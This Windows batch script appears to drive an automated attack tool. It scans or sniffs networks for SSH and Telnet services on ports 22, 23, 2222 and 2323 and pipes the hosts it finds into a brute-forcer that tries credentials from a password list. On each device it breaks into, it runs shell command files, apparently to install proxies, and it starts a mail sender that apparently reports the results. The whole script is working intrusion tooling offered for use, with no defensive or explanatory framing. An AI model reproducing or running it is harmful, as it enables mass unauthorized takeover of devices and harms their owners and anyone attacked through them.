
cd /D "%~dp0"

IF "%1"=="_sniff" (

"%~dp0scan_sniff.exe" -s -r -psn 22 -psn 23 -psn 2222 -psn 2323 | python "%~dp0python/scanned.py" | "%~dp0brut_ssh_telnet.exe" -r -m 128 -pt 23 -pt 2323 -ps 22 -ps 2222 -et 3 -es 3 -n -c "%~dp0../pass.txt" | python "%~dp0python/cmd_send.py" | "%~dp0cmd_ssh_telnet.exe" -r -m 128 -pt 23 -pt 2323 -ps 22 -ps 2222 -v 300 -g 600 -n -f "%~dp0../cmds_arch.sh" -f "%~dp0../cmds.sh" | python "%~dp0python/proxy_installed.py"

exit
)

IF "%1"=="_scan" (
"%~dp0scan_sniff.exe" -s -q -i 50 -w 10  -psc 22 -psc 23 -psc 2222 -psc 2323 | python "%~dp0python/scanned.py" | "%~dp0brut_ssh_telnet.exe" -r -m 128 -pt 23 -pt 2323 -ps 22 -ps 2222 -et 3 -es 3 -n -c "%~dp0../pass.txt" | python "%~dp0python/cmd_send.py" | "%~dp0cmd_ssh_telnet.exe" -r -m 128 -pt 23 -pt 2323 -ps 22 -ps 2222 -v 300 -g 600 -n -f "%~dp0../cmds_arch.sh" -f "%~dp0../cmds.sh" | python "%~dp0python/proxy_installed.py"

exit
)

IF "%1"=="_mail_send" (
python "%~dp0python/mail_sender.py"

exit
)

IF "%1"=="_process_chk" (
IF "%2"=="" (python "%~dp0python/process_checker.py") else (python "%~dp0python/process_checker.py" "%2")

exit
)

rem check is python modules installed
python "%~dp0python/test_modules.py"

if "%1"=="only_scan" (
	start "Scann" "%0" _scan
	start "Send mail" "%0" _mail_send
	start "Mail sender process checker" "%0" _process_chk only_scan
	exit
)

if "%1"=="only_sniff" (
	start "Sniff" "%0" _sniff
	start "Send mail" "%0" _mail_send
	start "Mail sender process checker" "%0" _process_chk only_sniff
	exit
)

start "Sniff" "%0" _sniff
start "Scann" "%0" _scan
start "Send mail" "%0" _mail_send
start "Mail sender process checker" "%0" _process_chk

